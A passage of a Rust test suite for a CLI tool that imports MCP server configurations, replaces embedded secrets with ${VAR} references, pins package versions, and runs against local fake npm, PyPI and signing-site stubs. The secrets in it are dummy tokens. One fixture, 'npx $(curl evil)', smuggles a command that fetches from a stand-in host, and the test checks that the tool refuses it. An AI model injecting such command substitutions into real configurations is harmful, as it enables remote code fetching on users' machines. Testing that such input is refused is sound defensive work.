//! MCP: a pasted setup, URL servers, secrets as ${VAR}, packages: kit new mcp --config, install-deps mcp (tests/sh/mcp.sh on
//! Linux and macOS, tests/ps/mcp.ps1 on Windows: their fixtures and step names differ, so each its own half). Secrets are made
//! here, not written out: never in any output or file kit writes.
use crate::ctx::{Ctx, Out};
use std::path::{Path, PathBuf};

#[allow(dead_code)]
mod jv {
    include!("../jv.rs");
}
use jv::{jf, jp, J};

/// what kit printed (its stdout alone where the call was kit_out: the old 2>/dev/null)
fn so(o: &Out) -> String {
    o.text().to_string()
}

pub fn run(t: &mut Ctx) {
    if t.win() {
        win(t)
    } else {
        unix(t)
    }
}

fn s1() -> String {
    ["ghp", "_Zq7Lm2Xc9Vb4Nn8Kk3Jj6Hh1Gg5Ff0Dd2Ss4"].concat()
}
fn s2() -> String {
    ["tok", "Val-9f8e7d"].concat()
}
fn s3() -> String {
    ["Ab3", "dEf5GhIj7KlMn9PqRs1Tu"].concat()
}
fn s4() -> String {
    ["pw", "Secret77"].concat()
}
/// grep -qx: a whole line of S
fn line(s: &str, l: &str) -> bool {
    s.lines().any(|x| x == l)
}
/// the output is one line (echo "$out" | wc -l)
fn one_line(s: &str) -> bool {
    !s.trim_end_matches('\n').contains('\n')
}
/// d["yaml"] split at new lines has L
fn yl(d: &J, l: &str) -> bool {
    d["yaml"].s().split('\n').any(|x| x == l)
}
fn ps(p: &Path) -> String {
    p.to_string_lossy().into_owned()
}
/// a file of the folders D (not following links) holds one of SS
fn holds(ds: &[&Path], ss: &[String]) -> bool {
    fn walk(d: &Path, ss: &[String]) -> bool {
        std::fs::read_dir(d).into_iter().flatten().flatten().any(|e| {
            let Ok(ft) = e.file_type() else { return false };
            if ft.is_dir() {
                walk(&e.path(), ss)
            } else if ft.is_file() {
                let b = std::fs::read(e.path()).unwrap_or_default();
                ss.iter().any(|s| b.windows(s.len()).any(|w| w == s.as_bytes()))
            } else {
                false
            }
        })
    }
    ds.iter().any(|d| walk(d, ss))
}
#[cfg(unix)]
fn exe(p: &Path) {
    use std::os::unix::fs::PermissionsExt;
    let _ = std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o755));
}
#[cfg(not(unix))]
fn exe(_: &Path) {}
#[cfg(unix)]
fn mode(p: &Path, m: u32) {
    use std::os::unix::fs::PermissionsExt;
    let _ = std::fs::set_permissions(p, std::fs::Permissions::from_mode(m));
}
#[cfg(not(unix))]
fn mode(_: &Path, _: u32) {}

/// a local PyPI (its JSON API: <name>/json) from folder D; its port.
/// shortcut: the thread stays until the runner ends (one idle listener), fine for one section
fn pypi(d: PathBuf) -> u16 {
    use std::io::{BufRead, BufReader, Write};
    let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = l.local_addr().unwrap().port();
    std::thread::spawn(move || {
        for mut s in l.incoming().flatten() {
            let mut r = BufReader::new(&s);
            let mut first = String::new();
            let _ = r.read_line(&mut first);
            loop {
                let mut h = String::new();
                if r.read_line(&mut h).unwrap_or(0) <= 2 {
                    break;
                }
            }
            let p = first.split(' ').nth(1).unwrap_or("/").split('?').next().unwrap_or("").trim_start_matches('/').to_string();
            let body = if p.split('/').any(|x| x == "..") { None } else { std::fs::read(d.join(&p)).ok().filter(|_| d.join(&p).is_file()) };
            let _ = match body {
                Some(b) => write!(s, "HTTP/1.0 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n", b.len()).and_then(|_| s.write_all(&b)),
                None => s.write_all(b"HTTP/1.0 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"),
            };
        }
    });
    port
}

/// (#679) a site for kit link: it registers the machine key it is sent, checks every signed call with ssh-keygen -Y verify
/// against it (a call it cannot verify: 401), and answers as the site does (a link pending once, then tokens; refresh r1 -> r2,
/// r2 revoked). LOG: each call's method, path, "ok", "bad" or "unsigned" (the registration: its proof in its body)
fn link_site(d: PathBuf, pend: PathBuf, log: std::sync::Arc<std::sync::Mutex<Vec<String>>>) -> u16 {
    use std::io::{BufRead, BufReader, Read, Write};
    let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = l.local_addr().unwrap().port();
    std::fs::create_dir_all(&d).unwrap();
    std::thread::spawn(move || {
        let mut polls = 0;
        for mut s in l.incoming().flatten() {
            let mut r = BufReader::new(&s);
            let mut first = String::new();
            let _ = r.read_line(&mut first);
            let mut hs = std::collections::HashMap::new();
            loop {
                let mut h = String::new();
                if r.read_line(&mut h).unwrap_or(0) <= 2 {
                    break;
                }
                if let Some((k, v)) = h.split_once(':') {
                    hs.insert(k.trim().to_ascii_lowercase(), v.trim().to_string());
                }
            }
            let mut body = vec![0u8; hs.get("content-length").and_then(|x| x.parse().ok()).unwrap_or(0)];
            let _ = r.read_exact(&mut body);
            let body = String::from_utf8_lossy(&body).to_string();
            let (m, path) = {
                let mut w = first.split(' ');
                (w.next().unwrap_or("").to_string(), w.next().unwrap_or("").to_string())
            };
            let field = |k: &str| body.split(&format!("\"{k}\":\"")).nth(1).and_then(|x| x.split('"').next()).unwrap_or("").to_string();
            let hv = |k: &str| hs.get(k).cloned().unwrap_or_default();
            // a signed call: the message kit signs, verified with the key registered
            let ok = hs.contains_key("x-machine-sig") && {
                let bh: String = kit_rs::sha::sha256(body.as_bytes()).iter().map(|b| format!("{b:02x}")).collect();
                let msg = format!("{m}\n{path}\n{}\n{}\n{bh}", hv("x-machine-ts"), hv("x-machine-nonce"));
                let sig = hv("x-machine-sig");
                let wrapped: String = sig.as_bytes().chunks(70).map(|c| format!("{}\n", String::from_utf8_lossy(c))).collect();
                std::fs::write(d.join("sig"), format!("-----BEGIN SSH SIGNATURE-----\n{wrapped}-----END SSH SIGNATURE-----\n")).unwrap();
                let pk = std::fs::read_to_string(d.join("pub")).unwrap_or_default();
                std::fs::write(d.join("allowed"), format!("{} {}\n", hv("x-machine-id"), pk.trim())).unwrap();
                let mut c = std::process::Command::new("ssh-keygen");
                c.args(["-Y", "verify", "-f"]).arg(d.join("allowed")).args(["-I", &hv("x-machine-id"), "-n", "kit-link", "-s"]).arg(d.join("sig"));
                c.stdin(std::process::Stdio::piped()).stdout(std::process::Stdio::null()).stderr(std::process::Stdio::null());
                c.spawn().ok().is_some_and(|mut ch| {
                    let _ = ch.stdin.take().unwrap().write_all(msg.as_bytes());
                    ch.wait().is_ok_and(|x| x.success())
                })
            };
            log.lock().unwrap().push(format!("{m} {path} {}", if ok { "ok" } else if hs.contains_key("x-machine-sig") { "bad" } else { "unsigned" }));
            let reg = path == "/api/v1/auth/machines";
            if path == "/api/v1/auth/machines/r9" {
                // (#492 action 449) while kit waits for jay's yes for the machine: the questions up for him
                let qs: Vec<String> = std::fs::read_dir(&pend).into_iter().flatten().flatten().filter(|e| e.file_name().to_string_lossy().starts_with("link-")).map(|e| format!("{}={}", e.file_name().to_string_lossy(), std::fs::read_to_string(e.path()).unwrap_or_default().replace('\n', " "))).collect();
                log.lock().unwrap().push(format!("approving {}", qs.join(" ; ")));
            }
            let a = match path.as_str() {
                "/api/v1/auth/machines" if !d.join("open").exists() => {
                    std::fs::write(d.join("open"), "").unwrap(); // (the first: jay has not opened the window yet)
                    r#"{"detail":"站長沒有開放登記"}"#.to_string()
                }
                "/api/v1/auth/machines" => {
                    // (#831) kit link's question for jay, hung after the first refusal and still up while it tries again
                    let q = std::fs::read_dir(&pend).into_iter().flatten().flatten().find(|e| e.file_name().to_string_lossy().starts_with("link-open-"));
                    log.lock().unwrap().push(format!("asked {}", q.and_then(|e| std::fs::read_to_string(e.path()).ok()).unwrap_or_default().replace('\n', " ")));
                    std::fs::write(d.join("pub"), field("pubkey")).unwrap();
                    r#"{"reg_id":"r9","approve_url":"https://example.com/links/r9","interval":1}"#.to_string()
                }
                // (#831) no answer while kit waits for jay's yes for the machine: kit keeps the registration's id
                "/api/v1/auth/machines/r9" if d.join("drop").exists() => continue,
                _ if !ok => r#"{"error":"bad_signature"}"#.to_string(),
                "/api/v1/auth/machines/r9" => r#"{"status":"approved","machine_id":"m9"}"#.to_string(),
                // (#829, t2j on e30cf621) the site gives no tier with just these scopes: HTTP 400
                "/api/v1/auth/links" if d.join("no-tier").exists() => r#"{"detail":"no tier gives these scopes","x400":1}"#.to_string(),
                "/api/v1/auth/links" if body == r#"{"scopes":["knowledge:read","classroom:read"]}"# => r#"{"link_id":"l9","device_code":"dc9","interval":1}"#.to_string(),
                // (#829) jay said no in Nook
                "/api/v1/auth/links/token" if d.join("deny").exists() => r#"{"error":"access_denied"}"#.to_string(),
                // (#829, t2j on e30cf621) linked, but the site gave fewer scopes than asked
                "/api/v1/auth/links/token" if d.join("short").exists() => r#"{"access_token":"a3","refresh_token":"r3","expires_in":3600,"scope":"knowledge:read"}"#.to_string(),
                "/api/v1/auth/links/token" => {
                    polls += 1;
                    if polls == 1 {
                        continue; // (#825) the first poll gets no answer at all: kit waits on, it does not give up
                    } else if polls == 2 {
                        "<html>502 Bad Gateway</html>".into() // (#825 行動 70) the site's proxy answers 5xx, not JSON: kit waits on
                    } else if polls == 3 {
                        r#"{"detail":"upstream unavailable","x503":1}"#.into() // (JSON, but HTTP 503: still waited on)
                    } else if polls == 4 {
                        r#"{"error":"authorization_pending"}"#.into()
                    } else {
                        r#"{"access_token":"a1","refresh_token":"r1","expires_in":30,"scope":"knowledge:read classroom:read"}"#.into()
                    }
                }
                "/api/v1/auth/links/refresh" if field("refresh_token") == "r1" => r#"{"access_token":"a2","refresh_token":"r2","expires_in":30}"#.to_string(),
                "/api/v1/auth/links/refresh" => r#"{"detail":{"error":"revoked"}}"#.to_string(),
                _ => "{}".to_string(),
            };
            let code = if a.starts_with("<html>502") { "502 Bad Gateway" } else if a.contains("\"x503\"") { "503 Service Unavailable" } else if a.contains("\"x400\"") { "400 Bad Request" } else if reg && a.contains("detail") { "403 Forbidden" } else if ok || reg { "200 OK" } else { "401 Unauthorized" };
            let _ = write!(s, "HTTP/1.0 {code}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{a}", a.len());
        }
    });
    port
}

// ---------- Linux, macOS (tests/sh/mcp.sh) ----------
fn unix(t: &mut Ctx) {
    let (s1, s2, s3, s4) = (s1(), s2(), s3(), s4());
    let mt = t.dir().join("mcpt");
    t.set_home("mcpt/home");
    let (mh, ms, mb) = (t.home(), mt.join("src"), t.bin());
    for d in [mh.join(".codex"), mh.join(".omp/agent"), ms.clone()] {
        std::fs::create_dir_all(&d).unwrap();
    }
    t.w(&ms.join("kit.yaml"), "name: src\n");
    // (a busy CI machine can take more than the default 5 s to answer node --version)
    t.env("KIT_PROBE_WAIT", "30");
    t.env("AGENTKIT_CONFIG", mh.join(".config/agentkit"));
    t.env("AGENTKIT_SOURCES", mh.join("agentkit"));
    let mtp = ps(&mt);
    // a fake npm: "view" says 9.8.7; "install" makes the package with a bin (no network)
    t.w(
        &mb.join("npm"),
        &format!(
            r#"#!/bin/sh
echo "$PWD $*" >> "{mtp}/npm.log"
case $1 in
view) case $2 in
      *@^1) printf '%s\n' "rng-srv@1.2.0 '1.2.0'" "rng-srv@1.10.1 '1.10.1'" "rng-srv@1.10.1-rc.1 '1.10.1-rc.1'" "rng-srv@1.9.0 '1.9.0'";;
      *@next) echo 2.0.0-rc.1;;
      *) echo 9.8.7;;
      esac;;
install) p=$(sed -n 's/.*"dependencies": {{"\([^"]*\)".*/\1/p' package.json); mkdir -p "node_modules/$p/dist"
         printf '{{"name": "%s", "bin": {{"gh-srv": "dist/cli.js"}}}}\n' "$p" > "node_modules/$p/package.json"; echo x > "node_modules/$p/dist/cli.js";;
esac
"#
        ),
    );
    exe(&mb.join("npm"));
    // a fake python3 for the venv: venv/bin/python, whose pip makes venv/bin/<package>
    t.w(
        &mb.join("python3"),
        &format!(
            r#"#!/bin/sh
L={mtp}
echo "$PWD $*" >> "$L/py.log"
[ "$1 $2" = "-m venv" ] || exit 0
mkdir -p "$3/bin"; printf '#!/bin/sh\nL=%s\n' "$L" > "$3/bin/python"
cat >> "$3/bin/python" <<'PEOF'
echo "$*" >> "$L/pip.log"
d=$(dirname "$0"); n=$(sed 's/[=<>].*//; s/\[.*//' requirements.txt)
for b in "$n" ctx; do printf '#!/bin/sh\n' > "$d/$b"; chmod +x "$d/$b"; done
PEOF
chmod +x "$3/bin/python"
"#
        ),
    );
    exe(&mb.join("python3"));
    t.w(&mt.join("pypi/ctx-srv/json"), "{\"info\": {\"version\": \"3.1.4\"}}\n");
    let port = pypi(mt.join("pypi"));
    t.env("KIT_PYPI_URL", format!("http://127.0.0.1:{port}"));
    let msp = ps(&ms);
    t.kit(&["init", &msp]);
    let f = |n: &str| ps(&mt.join(n));
    let npm_log = || std::fs::read_to_string(mt.join("npm.log")).unwrap_or_default();
    let my = |n: &str| ms.join("mcp").join(n);

    t.w(
        &mt.join("two.json"),
        &format!(
            "{{\"mcpServers\": {{\n  \"GitHub Server\": {{\"command\": \"npx\", \"args\": [\"-y\", \"@modelcontextprotocol/server-github\"], \"env\": {{\"GITHUB_PERSONAL_ACCESS_TOKEN\": \"{s1}\", \"LOG_LEVEL\": \"info\"}}}},\n  \"web\": {{\"type\": \"http\", \"url\": \"https://mcp.example.com/mcp?lang=en\", \"headers\": {{\"Authorization\": \"Bearer {s2}\", \"X-Api-Key\": \"{s3}\", \"X-Plain\": \"v1\"}}}}}}}}\n"
        ),
    );
    let two = f("two.json");
    let o = t.kit_out(&["new", "mcp", "--config", &two, "--look"]);
    let d = jp(&so(&o));
    t.check(
        "paste: several servers -> several_servers with their names, nothing written",
        o.rc != 0 && d["error"]["code"].s() == "several_servers" && d["error"]["servers"] == jp(r#"["GitHub Server","web"]"#) && !ms.join("mcp").exists(),
        &[&o],
    );
    let o = t.kit_out(&["new", "mcp", "nope", "--config", &two, "--look"]);
    t.check("paste: a name not in it -> not_found", o.rc != 0 && so(&o).contains("\"code\": \"not_found\""), &[&o]);
    let o = t.kit_out(&["new", "mcp", "github-server", "--config", &two, "--look"]);
    let (out, d) = (so(&o), jp(&so(&o)));
    t.check(
        "paste --look (JSON): one line, name, type, secrets by name, vars, requires, pinned package",
        o.rc == 0
            && one_line(&out)
            && d["name"].s() == "github-server"
            && d["source"].s() == "src"
            && d["exists"] == J::Bool(false)
            && d["type"].s() == "stdio"
            && d["secrets"] == jp(r#"[{"where":"env.GITHUB_PERSONAL_ACCESS_TOKEN","var":"GITHUB_PERSONAL_ACCESS_TOKEN"}]"#)
            && d["vars"] == jp(r#"["GITHUB_PERSONAL_ACCESS_TOKEN"]"#)
            && d["requires"] == jp(r#"["node"]"#)
            && d["packages"] == jp(r#"[{"kind":"npm","package":"@modelcontextprotocol/server-github","version":"9.8.7","bad":""}]"#)
            && d["yaml"].s().contains("server-github@9.8.7")
            && d["path"].s().ends_with("/mcp/github-server.yaml"),
        &[&out],
    );
    let nl = npm_log();
    t.check(
        "paste --look: npm view ran outside the source (no .npmrc of a project)",
        nl.contains("view @modelcontextprotocol/server-github version") && !nl.lines().any(|l| l.starts_with(&format!("{msp} "))),
        &[&nl],
    );
    t.check("paste --look writes nothing", !ms.join("mcp").exists(), &[]);
    let o = t.kit(&["new", "mcp", "github-server", "--config", &two]);
    let y = t.read(&my("github-server.yaml"));
    t.check(
        "paste: writes mcp/<name>.yaml, says the variable names",
        o.rc == 0
            && my("github-server.yaml").is_file()
            && o.has("${GITHUB_PERSONAL_ACCESS_TOKEN}")
            && line(&y, "  GITHUB_PERSONAL_ACCESS_TOKEN: ${GITHUB_PERSONAL_ACCESS_TOKEN}")
            && line(&y, "  - \"@modelcontextprotocol/server-github@9.8.7\""),
        &[&o, &y],
    );
    let o = t.kit(&["new", "mcp", "web", "--config", &two]);
    let y = t.read(&my("web.yaml"));
    t.check(
        "paste http: type, url, secret headers as ${VAR}, Bearer kept",
        o.rc == 0
            && line(&y, "type: http")
            && line(&y, "url: \"https://mcp.example.com/mcp?lang=en\"")
            && line(&y, "  X-Api-Key: ${WEB_API_KEY}")
            && line(&y, "  Authorization: \"Bearer ${WEB_TOKEN}\"")
            && line(&y, "  X-Plain: v1"),
        &[&o, &y],
    );
    let o = t.kit(&["new", "mcp", "web", "--config", &two]);
    t.check("paste: the name is taken -> exists", o.rc != 0, &[&o]);
    let o = t.kit_out(&["new", "mcp", "web", "--config", &two, "--look"]);
    let d = jp(&so(&o));
    t.check("paste --look: an existing name says exists, its path", d["exists"] == J::Bool(true) && d["path"].s().ends_with("/mcp/web.yaml"), &[&o]);

    // the other forms: claude mcp add (http, stdio), codex mcp add, Codex config.toml, a bare object
    t.w(&mt.join("c1.txt"), &format!("claude mcp add --transport sse -s user events https://events.example.com/sse \\\n  -H \"X-Api-Key: {s3}\"\n"));
    let o = t.kit(&["new", "mcp", "--config", &f("c1.txt")]);
    let y = t.read(&my("events.yaml"));
    t.check("paste claude mcp add (sse, -H, a line continued with \\)", o.rc == 0 && line(&y, "type: sse") && line(&y, "  X-Api-Key: ${EVENTS_API_KEY}"), &[&o, &y]);
    t.w(&mt.join("c2.txt"), &format!("claude mcp add ctx -e API_KEY={s4} -e MODE=fast -- uvx --from ctx-srv ctx --verbose\n"));
    let o = t.kit(&["new", "mcp", "--config", &f("c2.txt")]);
    let y = t.read(&my("ctx.yaml"));
    t.check(
        "paste claude mcp add (stdio, -e): the PyPI version pinned (--from pkg==ver)",
        o.rc == 0 && line(&y, "  - ctx-srv==3.1.4") && line(&y, "  API_KEY: ${API_KEY}") && line(&y, "  MODE: fast"),
        &[&o, &y],
    );
    t.w(&mt.join("c3.txt"), "codex mcp add docs --env DOCS_TOKEN=$DOCS_TOKEN -- node /opt/docs/server.js\n");
    let o = t.kit(&["new", "mcp", "--config", &f("c3.txt")]);
    let y = t.read(&my("docs.yaml"));
    t.check("paste codex mcp add: $VAR becomes ${VAR}", o.rc == 0 && line(&y, "  DOCS_TOKEN: ${DOCS_TOKEN}") && line(&y, "command: node"), &[&o, &y]);
    t.w(
        &mt.join("c4.toml"),
        "# Codex\n[mcp_servers.st]\ncommand = \"node\"\nargs = [\n  \"-y\", # a comment\n  'lit\\eral',\n]\nenv_vars = [\"ST_TOKEN\"]\n[mcp_servers.st.env]\nFOO = \"bar\"\n\n[mcp_servers.remote]\nurl = \"https://r.example.com/mcp\"\nbearer_token_env_var = \"R_TOKEN\"\nhttp_headers = { \"X-Team\" = \"a\" }\nstartup_timeout_sec = 20\n",
    );
    let c4 = f("c4.toml");
    let o = t.kit_out(&["new", "mcp", "--config", &c4, "--look"]);
    t.check("paste Codex config.toml: two servers -> several_servers", o.rc != 0 && so(&o).contains("\"servers\": [\"st\", \"remote\"]"), &[&o]);
    let o = t.kit_out(&["new", "mcp", "st", "--config", &c4, "--look"]);
    let d = jp(&so(&o));
    t.check(
        "paste Codex config.toml (stdio): args over lines, comments, a literal string, env_vars -> ${VAR}, env table",
        d["type"].s() == "stdio" && yl(&d, "  - -y") && yl(&d, "  - 'lit\\eral'") && yl(&d, "  ST_TOKEN: ${ST_TOKEN}") && yl(&d, "  FOO: bar"),
        &[&o],
    );
    let o = t.kit(&["new", "mcp", "remote", "--config", &c4]);
    let y = t.read(&my("remote.yaml"));
    t.check(
        "paste Codex config.toml (bearer_token_env_var -> Authorization: Bearer ${VAR})",
        o.rc == 0 && line(&y, "  Authorization: \"Bearer ${R_TOKEN}\"") && line(&y, "  X-Team: a"),
        &[&o, &y],
    );
    t.w(&mt.join("c8.json"), &format!("{{\"q\": {{\"url\": \"https://q.example.com/mcp?token={s3}\"}}}}\n"));
    let o = t.kit(&["new", "mcp", "--config", &f("c8.json")]);
    let y = t.read(&my("q.yaml"));
    t.check(
        "paste: a url without type is http, a secret in its query becomes ${VAR}",
        o.rc == 0 && line(&y, "type: http") && line(&y, "url: \"https://q.example.com/mcp?token=${Q_TOKEN}\""),
        &[&o, &y],
    );
    t.w(&mt.join("c5.json"), "{\"command\": \"docker\", \"args\": [\"run\", \"-i\", \"--rm\", \"img\"]}\n");
    let c5 = f("c5.json");
    let o = t.kit_out(&["new", "mcp", "--config", &c5, "--look"]);
    t.check("paste a bare object without a name -> no_name", o.rc != 0 && so(&o).contains("\"code\": \"no_name\""), &[&o]);
    let o = t.kit_out(&["new", "mcp", "dock", "--config", &c5, "--look"]);
    let d = jp(&so(&o));
    t.check("paste docker: needs docker, no package", d["requires"] == jp(r#"["docker"]"#) && d["packages"] == jp("[]"), &[&o]);
    t.w(&mt.join("c6.json"), "{\"x\": {\"command\": \"a\",");
    let o = t.kit_out(&["new", "mcp", "--config", &f("c6.json"), "--look"]);
    t.check("paste: not JSON -> bad_config", o.rc != 0 && so(&o).contains("\"code\": \"bad_config\""), &[&o]);
    t.w(&mt.join("c7.txt"), "claude mcp add x -- npx $(curl evil)\n");
    let o = t.kit_out(&["new", "mcp", "--config", &f("c7.txt"), "--look"]);
    t.check("paste: $( ) is refused", o.rc != 0 && so(&o).contains("\"code\": \"bad_config\""), &[&o]);
    let o = t.kit2_in("claude mcp add piped -e K=v -- uvx piped-srv@2.0.0\n".as_bytes(), &["new", "mcp", "--config", "-", "--look"]);
    let d = jp(&o.out);
    t.check("paste from stdin (--config -)", d["name"].s() == "piped" && d["packages"][0]["version"].s() == "2.0.0", &[&o]);

    // more secrets: a name with PASS / PWD in it, a secret as the default of ${VAR:-…}; words are not secrets
    t.w(
        &mt.join("c9.json"),
        &format!("{{\"1Password\": {{\"command\": \"npx\", \"args\": [\"-y\", \"rng-srv@^1\", \"--workspace=AcmeCorpProduction2024\", \"https://h.example.com/WorkspaceAcme2024Main/mcp\", \"--key={s3}\"], \"env\": {{\"DB_PASS\": \"{s4}\", \"MYSQL_PWD\": \"x{s4}\", \"API_TOKEN\": \"${{API_TOKEN:-{s1}}}\", \"LOG\": \"${{LOG_LEVEL:-info}}\"}}}}}}\n"),
    );
    let o = t.kit_out(&["new", "mcp", "--config", &f("c9.json"), "--look"]);
    let d9 = jp(&so(&o));
    t.check(
        "paste: DB_PASS, MYSQL_PWD and a secret default ${VAR:-…} become ${VAR}; a name starting with a digit gets MCP_",
        o.rc == 0
            && d9["name"].s() == "1password"
            && d9["secrets"] == jp(r#"[{"where":"env.API_TOKEN","var":"API_TOKEN"},{"where":"env.DB_PASS","var":"DB_PASS"},{"where":"env.MYSQL_PWD","var":"MYSQL_PWD"},{"where":"args[5]","var":"MCP_1PASSWORD_KEY"}]"#)
            && yl(&d9, "  API_TOKEN: ${API_TOKEN}")
            && yl(&d9, "  LOG: ${LOG_LEVEL:-info}")
            && yl(&d9, "  - --key=${MCP_1PASSWORD_KEY}"),
        &[&o],
    );
    t.check(
        "paste: words and a URL path of words are not secrets",
        yl(&d9, "  - --workspace=AcmeCorpProduction2024") && yl(&d9, "  - https://h.example.com/WorkspaceAcme2024Main/mcp"),
        &[&o],
    );
    let nl = npm_log();
    t.check(
        "paste: an npm range is pinned to the highest version that matches it (asked with the range), and says so",
        d9["packages"][0]["version"].s() == "1.10.1"
            && yl(&d9, "  - rng-srv@1.10.1")
            && d9["warnings"] == J::Arr(vec![J::Str("套件 rng-srv 原本寫 @^1：固定在 1.10.1 版（符合 ^1 的最新版本）".into())])
            && nl.contains("view rng-srv@^1 version"),
        &[&o, &nl],
    );
    t.w(&mt.join("c10.json"), "{\"nx\": {\"command\": \"npx\", \"args\": [\"tag-srv@next\", \"--x\"]}}\n");
    let o = t.kit_out(&["new", "mcp", "--config", &f("c10.json"), "--look"]);
    let d = jp(&so(&o));
    t.check(
        "paste: an npm tag is pinned to its version, and says so",
        d["packages"][0]["version"].s() == "2.0.0-rc.1" && d["yaml"].s().contains("tag-srv@2.0.0-rc.1") && d["warnings"][0].s().contains("原本寫 @next：固定在 2.0.0-rc.1 版"),
        &[&o],
    );
    t.w(&mt.join("c11.json"), "{\"mcpServers\": {\"\u{212A}ube\": {\"command\": \"x\"}}}\n");
    let o = t.kit_out(&["new", "mcp", "--config", &f("c11.json"), "--look"]);
    t.check("paste: the name is made from A-Z, a-z, 0-9 only (the Kelvin sign is not a k)", jp(&so(&o))["name"].s() == "ube", &[&o]);
    t.w(&mt.join("c12.txt"), &format!("claude mcp add --transport http 1pw https://pw.example.com/mcp -H \"Authorization: Bearer {s2}\"\n"));
    let o = t.kit_out(&["new", "mcp", "--config", &f("c12.txt"), "--look"]);
    t.check(
        "paste: a header secret of a server named 1pw -> ${MCP_1PW_TOKEN}",
        jp(&so(&o))["secrets"] == jp(r#"[{"where":"headers.Authorization","var":"MCP_1PW_TOKEN"}]"#),
        &[&o],
    );
    // gawk 5.2.1 died with "free(): double free" in mcp.awk on a server without a url: read here as kit-rs reads it (yaml.awk and
    // mcp.awk -v mode=yaml, in kit_rs::check and kit_rs::mcp)
    t.w(&mt.join("c13.txt"), "claude mcp add codegraph -- codegraph serve --mcp\n");
    let o = t.kit(&["new", "mcp", "--config", &f("c13.txt")]);
    let cg = my("codegraph.yaml");
    let y = t.read(&cg);
    let (ls, _) = kit_rs::check::yaml(ps(&cg).as_bytes(), y.as_bytes(), false);
    let input: Vec<u8> = ls.iter().flat_map(|l| l.iter().copied().chain([b'\n'])).collect();
    let o2 = String::from_utf8_lossy(&kit_rs::mcp::yaml_info(&input, b"codegraph")).into_owned();
    t.check(
        "paste a server without a url (codegraph serve --mcp), then read its yaml (kit add, sync, list): no crash, stdio",
        o.rc == 0 && o2.trim_end_matches('\n') == "T\tstdio" && line(&y, "command: codegraph"),
        &[&o, &o2],
    );
    t.w(&mt.join("c14.json"), "{\"cg\": {\"command\": \"x\", \"args\": [{\"b\": 2}, \"y\"]}}\n");
    let o = t.kit_out(&["new", "mcp", "--config", &f("c14.json"), "--look"]);
    let d = jp(&so(&o));
    t.check("paste: an args item kit skips ({...}) is an empty one, no crash", o.rc == 0 && yl(&d, "  - \"\"") && yl(&d, "  - \"y\""), &[&o]);

    // kit new: a failure is a failure (the error JSON only, exit not 0, nothing said to be made)
    let o = t.kit_out(&["new", "mcp", "dock", "--config", &c5, "--to", "nosuch", "--look"]);
    t.check("new mcp --look --to nosuch: only the error JSON, exit 1", o.rc != 0 && one_line(&so(&o)) && so(&o).contains("\"code\": \"no_source\""), &[&o]);
    let o = t.kit(&["new", "mcp", "dock", "--config", &c5, "--to", "nosuch"]);
    t.check("new mcp --to nosuch: exit 1, nothing made", o.rc != 0 && !o.has("已建立") && !my("dock.yaml").exists(), &[&o]);
    let o = t.kit(&["new", "rule", "zz", "--to", "nosuch"]);
    t.check("new rule --to nosuch: exit 1, nothing made", o.rc != 0 && !o.has("已建立"), &[&o]);
    mode(&ms.join("mcp"), 0o555);
    let o = t.kit(&["new", "mcp", "dock", "--config", &c5]);
    t.check("new mcp: a file kit cannot write is an error", o.rc != 0 && o.has("沒辦法寫") && !o.has("已建立"), &[&o]);
    let o = t.kit(&["new", "mcp", "dock2"]);
    t.check("new mcp (skeleton): a file kit cannot write is an error", o.rc != 0 && o.has("沒辦法寫") && !o.has("已建立"), &[&o]);
    mode(&ms.join("mcp"), 0o755);
    let o = t.kit(&["check", &msp]);
    t.check("check: the pasted ones pass", o.rc == 0, &[&o]);

    // kit check refuses a secret written in the source, without printing it
    let leak = my("leak.yaml");
    t.w(&leak, &format!("command: x\nenv:\n  API_TOKEN: {s4}\n"));
    let o = t.kit(&["check", &msp]);
    t.check(
        "check: a literal secret in an MCP yaml fails, the value is not printed",
        o.rc != 0 && o.has("mcp/leak.yaml: env.API_TOKEN 看起來是密碼或 token") && !o.has(&s4),
        &[&o],
    );
    t.w(&leak, &format!("command: x\nenv:\n  DB_PASS: {s4}\n"));
    let o = t.kit(&["check", &msp]);
    t.check("check: DB_PASS written in the yaml fails", o.rc != 0 && o.has("env.DB_PASS 看起來是密碼或 token") && !o.has(&s4), &[&o]);
    t.w(&leak, &format!("command: x\nenv:\n  API_TOKEN: ${{API_TOKEN:-{s4}}}\n  LOG: ${{LOG:-info}}\n"));
    let o = t.kit(&["check", &msp]);
    t.check(
        "check: a secret as the default of ${VAR:-…} fails (a plain default does not)",
        o.rc != 0 && o.has("env.API_TOKEN 看起來是密碼或 token") && !o.has("env.LOG") && !o.has(&s4),
        &[&o],
    );
    let args_leak = format!("command: x\nargs: [--workspace=AcmeCorpProduction2024, \"--id={s3}\", --path=WorkspaceAcme2024Main]\n");
    t.w(&leak, &args_leak);
    let o = t.kit(&["check", &msp]);
    t.check("check: a long random value fails, words do not", o.rc != 0 && o.has("args[2] 看起來是密碼或 token") && !o.has("args[1]") && !o.has("args[3]"), &[&o]);
    t.w(&leak, &format!("{args_leak}not_secret: [\"args[2]\"]\n"));
    let o = t.kit(&["check", &msp]);
    t.check("check: not_secret: [args[2]] lets it pass", o.rc == 0, &[&o]);
    let o = t.kit_out(&["list", "--json"]);
    let d = jp(&so(&o));
    t.check("list --json: a not_secret field is no variable", item(&d, "leak")["vars"] == jp("[]"), &[&o]);
    let _ = std::fs::remove_file(&leak);
    t.w(&my("badtype.yaml"), "type: ftp\nurl: x\n");
    let o = t.kit(&["check", &msp]);
    t.check("check: a type kit does not know", o.rc != 0 && o.has("type 只能是 stdio、http 或 sse"), &[&o]);
    let _ = std::fs::remove_file(my("badtype.yaml"));

    // sync: each tool's file, stdio and http
    let mut add_err = String::new();
    for n in ["github-server", "web", "events", "ctx", "docs", "q"] {
        add_err += &t.kit2(&["add", "mcp", n]).err;
    }
    let cjp = mh.join(".claude.json");
    let cj = jf(&cjp);
    let cjs = t.read(&cjp);
    let g = &cj["mcpServers"]["github-server"];
    t.check(
        "Claude: stdio as before (no type), env with ${VAR}",
        g.ok() && !g.has("type") && g["command"].s() == "npx" && g["env"]["GITHUB_PERSONAL_ACCESS_TOKEN"].s() == "${GITHUB_PERSONAL_ACCESS_TOKEN}",
        &[&cjs],
    );
    t.check(
